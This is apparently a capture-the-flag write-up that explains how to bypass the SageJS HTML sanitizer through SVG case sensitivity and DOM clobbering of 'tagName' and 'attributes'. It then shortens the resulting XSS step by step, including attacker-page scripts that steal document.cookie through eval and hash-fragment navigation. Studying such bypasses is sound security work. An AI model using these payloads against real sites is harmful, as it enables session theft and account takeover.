# sagejs

The idea of this challenge is to use DOM clobbering to bypass a real-world HTML sanitizer, then golf the resulting XSS as short as possible.

The page in [`src/index.html`](src/index.html) takes its HTML from the fragment and renders it automatically:

```js
source.value = decodeURIComponent(location.hash.slice(1));

async function render() {
  destination.replaceChildren();
  location.hash = encodeURIComponent(source.value);
  if (!source.value) return;
  await renderMimeBundle(destination, { "text/html": source.value });
}

render();
```

`renderSanitizedHtml` comes from real [SageJS output renderer](https://github.com/sagemathinc/sagejs/blob/main/website/live/output-renderer.mjs) and calls  `renderSanitizedHtml()` for `text/html`. To sanitize it, the input is passed into a `<template>` element. Then it traverses the inert DOM to remove event handlers and some other dangerous tags & attributes:

```js
const BLOCKED_HTML_ELEMENTS = new Set([
  "BASE", "BUTTON", "EMBED", "FORM", "IFRAME", "INPUT", "LINK", "META",
  "OBJECT", "OPTION", "SCRIPT", "SELECT", "STYLE", "SVG", "TEXTAREA",
]);

for (const element of [...template.content.querySelectorAll("*")]) {
  if (BLOCKED_HTML_ELEMENTS.has(element.tagName)) {
    element.replaceWith(document.createTextNode(element.textContent ?? ""));
    continue;
  }
  for (const attribute of [...element.attributes]) {
    const name = attribute.name.toLowerCase();
    if (
      name.startsWith("on") ||
      name === "style" ||
      name === "srcdoc" ||
      ((name === "href" || name === "src") && !safeHtmlUrl(attribute.value, name))
    ) {
      element.removeAttribute(attribute.name);
    }
  }
}

const wrapper = document.createElement("div");
wrapper.append(template.content);
destination.append(wrapper);
```

The blocked list of elements and attributes seems quite solid. So can we find any bugs in *the way* they check things?

Firstly, `BLOCKED_HTML_ELEMENTS` is checked case sensitively, the code assumes `element.tagName` is uppercase. This is true in HTML, where tag names are case insensitive and always returned uppercase so the blocklist is sufficient. But in XML (SVG), tag names *are* case sensitive. `<a>` is different from `<A>`. For that reason their `.tagName` does return the exact name, not uppercased. A simple `<svg><script>` has tag names `svg` and `script` (not `SCRIPT`), so passes the checks:

```html
<svg><script>alert(origin)</script>
```

However, inputting this to the website does not yet trigger an alert. While the element makes it into the DOM untouched, the way of inserting via `template.content` makes all parsed script tags gain an "already executed" bit, even though it wasn't able to execute within the template. This is the same behavior as [`.innerHTML=`](https://developer.mozilla.org/en-US/docs/Web/API/Element/innerHTML#security_considerations) has, it doesn't execute script tags.  
One common bypass is to wrap it into an `<iframe srcdoc="...">`, but in this case that is still blocked because the `srcdoc` attribute is explicitly checked by the sanitizer via `attribute.name.toLowerCase()`. No case sensitivity bypasses there.

Another possibility that gets closer is using `xlink:href` in SVG, because only an exact match for `href` has its value checked with `safeHtmlUrl()`. This makes a one-click XSS possible:

```HTML
<svg><a xlink:href="javascript:alert(origin)"><text x=20 y=20>XSS</text></a>
```

Clicking the "XSS" text alerts the origin. But the bot won't click anything, so this kind of `<a>` payload is useless as well.

## DOM Clobbering

The idea that *does work* in the end is [DOM Clobbering](https://portswigger.net/web-security/dom-based/dom-clobbering). The sanitizing code is reading many properties off of our elements, like [`.tagName`](https://developer.mozilla.org/en-US/docs/Web/API/Element/tagName) and [`.attributes`](https://developer.mozilla.org/en-US/docs/Web/API/Element/attributes). These are standard properties in the `Element` prototype, but one edge case is that `<form>` elements specifically expose their inputs dynamically via their `name=` attribute as a property on the form. As an example:

```html
<form id="form">
  <input name="username">
```

Makes `form.username` return the `<input name="username">` element. Because these are set on `HTMLFormElement`, they have a higher priority than the prototype attributes like `.attributes`. So if you name an input `attributes`, `form.attributes` suddenly returns a HTML element instead of a list of attributes.  
`[...form.attributes]` will still fail with "... is not iterable", but we can fix that by creating 2 inputs named `attributes`. Because in that case, `.attributes` doesn't return the first or last, but rather both in an array the code can iterate over!

```html
<form>
  <input name="attributes">
  <input name="attributes">
```

The app now reads `attribute.name.toLowerCase()`, which is dicey, because it assumes it'll get an [`Attr`](https://developer.mozilla.org/en-US/docs/Web/API/Attr) but actually got an [`HTMLInputElement`](https://developer.mozilla.org/en-US/docs/Web/API/HTMLInputElement) that we clobbered. Luckily, both have a `.name` string attribute. On an `<input>`, it's just the `name=` attribute value. That doesn't hit blocklist checks so the element passes without its real attributes being checked!

Lastly, `FORM` is technically in `BLOCKED_HTML_ELEMENTS`. But we can just do the same with `element.tagName` so it checks if another random `<input>` is in a list of strings, which will never be the case.  
This allows us to add arbitrary attributes to the `<form>` tag. One that works on any tag and does not need user interaction is [`oncontentvisibilityautostatechange=`](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet#oncontentvisibilityautostatechange):

```html
<form oncontentvisibilityautostatechange="alert(origin)" style="display:block;content-visibility:auto">
  <input name="tagName">
  <input name="attributes">
  <input name="attributes">
```

Inputting this into the app, we have our first successful XSS!

http://localhost:8000/#%3Cform%20oncontentvisibilityautostatechange%3D%22console.log(document.cookie)%22%20style%3D%22display%3Ablock%3Bcontent-visibility%3Aauto%22%3E%0A%20%20%3Cinput%20name%3D%22tagName%22%3E%0A%20%20%3Cinput%20name%3D%22attributes%22%3E%0A%20%20%3Cinput%20name%3D%22attributes%22%3E

Replacing `alert(origin)` with `console.log(document.cookie)`, we can submit the URL to the bot and log a solve of 199 characters. Now time for some ⛳!

## Shorter clobbering

Not only `name=` becomes a property under forms, `id=` works as well. Not only is this 2 characters shorter for each input, but we can even combine two inputs into one with a different name and ID to function as clobbering both:

```html
<form oncontentvisibilityautostatechange=console.log(document.cookie) style=content-visibility:auto><input name=attributes id=tagName><input name=attributes>
```

Removing the unnecessary whitespace and `display:block` too, we are already at 157 characters. Here, it gets harder though.

One useful find is that while `<input>` was not iterable as `[...element.attributes]` before, more elements can clobber inside a form. `<select>` works just as well, and is actually iterable:

```js
[...document.createElement("input")] // Uncaught TypeError: ... is not iterable
[...document.createElement("select")] // []
```

That makes it so we don't need a 2nd `attributes` name, just one will suffice, and it can hold the `id=` too for a length of 135:

```html
<form oncontentvisibilityautostatechange=console.log(document.cookie) style=content-visibility:auto><select name=attributes id=tagName>
```

## Shorter event handler

In our payload, the event handler name takes up 25% of the payload on its own. There has to be something shorter, but keep in mind it still needs to work without user interaction. Looking through the [PortSwigger cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet) and filtering for `form` elements we find a short one:

```html
<form onfocus=alert(1) autofocus tabindex=1>
```

Giving an element a `tabindex` makes it focusable, and with `autofocus` we can instantly trigger the `onfocus` event handler on load. Let's apply it to our payload:

```html
<form onfocus=console.log(document.cookie) tabindex=1 autofocus><select name=attributes id=tagName>
```

That works, and gets us just below 100 with 99 characters!

We can even do a little better with `id=x` rather than `autofocus`, and then focusing the element by reference with `#x` in the URL. However, the hash fragment is currently where our HTML payload is stored and read by the application. We'd need to set it to the HTML payload on load, and then to `x` to trigger the focus handler. Luckily we can do just that with a *window reference*, because same-document hash navigations are allowed to be triggered by a totally other origin.

So, we'll open the target page first with the HTML payload, then wait for it to be rendered, and finally navigate it to `#x`:

```html
<script>
  const HOST = "http://localhost:8000";
  w = window.open(HOST + "#" + encodeURIComponent(`<form onfocus=console.log(document.cookie) tabindex=1 id=x><select name=attributes id=tagName>`));
  setTimeout(() => {
    w.location = HOST + "#x";
  }, 1000);
</script>
```

What's interesting here is that we need to give the attacker's page as the initial URL to the bot now. It will still trace all navigations and notice the longest hash fragment navigated to is the HTML payload of length 94 (the second `#x` also counts as 1, but only the longest counts).

The fact that we have to do `tabindex=1` in order to make the form focusable is still a bit annoying. And we can actually improve that. [`onfocusin`](https://developer.mozilla.org/en-US/docs/Web/API/Element/focusin_event) "bubbles", meaning that focus events *inside* the form trigger it too. Unfortunately our `<select>` can't be re-used because it is in `BLOCKED_HTML_ELEMENTS` and removed (only used to clobber during sanitization). We can make a short `<a>` element though to do the job:

```html
<form onfocusin=console.log(document.cookie)><a href id=x><select name=attributes id=tagName>
```

That saves 1 character bringing our length down to 93.

## Shorter JavaScript payload

Another potentially obvious area of improvement is the `console.log(document.cookie)` payload itself. If we just find a shorter way to read and evaluate code from some other unmeasured area, that could shorten the payload a lot further. [nj.rs](https://nj.rs/) holds a few more ideas for short "evaluate" snippets. `eval(name)` looks nice, it should work by giving the payload window a `name` during `window.open()` (2nd argument). But trying it in our `<form>`, nothing seems to happen. We can debug why if we briefly change the payload to `debugger` to trigger breakpoint in the context of our script execution.

Good to know is that in event handlers on HTML elements, everything is relative to `this`. It is the `<form>` element, and `name` in our payload is actually `this.name` which returns [`HTMLFormElement`'s `name` attribute](https://developer.mozilla.org/en-US/docs/Web/API/HTMLFormElement/name) instead of [`window.name`](https://developer.mozilla.org/en-US/docs/Web/API/Window/name).  
We can use `eval(window.name)`, it already saves 11 characters bringing us down to 82 characters:

```html
<script>
  const HOST = "http://localhost:8000";
  w = window.open(HOST + "#" + encodeURIComponent(`<form onfocusin=eval(window.name)><a href id=x><select name=attributes id=tagName>`), "console.log(document.cookie)");
  setTimeout(() => {
    w.location = HOST + "#x";
  }, 1000);
</script>
```

Now there's one more improvement we can do, and it comes from nj.rs as well. It shows `` eval(`'`+URL) `` as a potential payload. This one actually only works in event handlers, not the global context. Because in a global context, this resolves to the [`URL()` constructor](https://developer.mozilla.org/en-US/docs/Web/API/URL/URL), while on elements it hits [`document.URL`](https://developer.mozilla.org/en-US/docs/Web/API/Document/URL) first.

```html
<script>console.log(URL)</script>
<img src onerror="console.log(URL)">
```

On `https://attacker.tld/?x='a#'a`, this logs:

1. `URL() { [native code] }`
2. `https://attacker.tld/?x=%27a#'a`

The idea is to prepend `'` to the URL to open a string when it is `eval()`'ed, then in a hash fragment write `'` to close the garbage string and start writing the actual payload. If we set the URL to `#'-console.log(document.cookie)` and run `` eval(`'`+document.URL) `` in the Console, it works!

Now if we want to implement it into our payload, we hit one more problem. We use `#x` to trigger the `id=x` focus event and the JavaScript, but we need `#'-console.log(document.cookie)` to make that JavaScript do something useful.

You might think we have to win a race condition, but we can be smarter to make it 100% consistent. Focus can only trigger if a tab is visible, but it still stores the fact that it is *going to* focus the referenced element from the hash fragment, even if it navigates away before gaining focus. The moment the tab becomes visible again, the focus triggers and the *current* hash fragment is read, which we can change in the mean time. Opening a window automatically hides the opener and via `window.close()`, we can make the browser fall back to it again to make it visible.

So what we can do is:

1. From tab 1, open a new tab 2 (tab 2 becomes visible)
2. Navigate tab 1 to the HTML payload, it renders
3. From tab 2, use `opener.location` to navigate tab 1 to `#x` in the background, storing the `focus` event for when it becomes visible
4. From tab 2, navigate tab 1 to `#'-console.log(document.cookie)` to have the correct payload in `document.URL`
5. Close tab 2
6. Browser falls back to tab 1, executing its stored `focus` event and evaluating `'http://localhost:8000/#'-console.log(document.cookie)`

In code, we should have this be our first page (`index.html`):

```html
<script>
  window.open("/tab.html");
</script>
```

Then `tab.html` can do the actual payload logic while the `opener` is hidden:

```html
<script>
  const HOST = "http://localhost:8000";
  const html = "<form onfocusin=eval(`'`+URL)><a id=x href><select id=attributes name=tagName>";
  
  opener.location.href = HOST + "#" + encodeURIComponent(html);
  setTimeout(() => {
    opener.location = HOST + "#x";
    opener.location = HOST + "#'-console.log(document.cookie)";
    window.close();
  }, 1000);
</script>
```

The bot observes 3 hash fragment payloads:

1. `` <form onfocusin=eval(`'`+URL)><a id=x href><select id=attributes name=tagName> `` (78)
2. `x` (1)
3. `'-console.log(document.cookie)` (30)

The longest counts, so 78 is our final score. That's the best I could do! See the HTML files in [`solve/`](solve/).
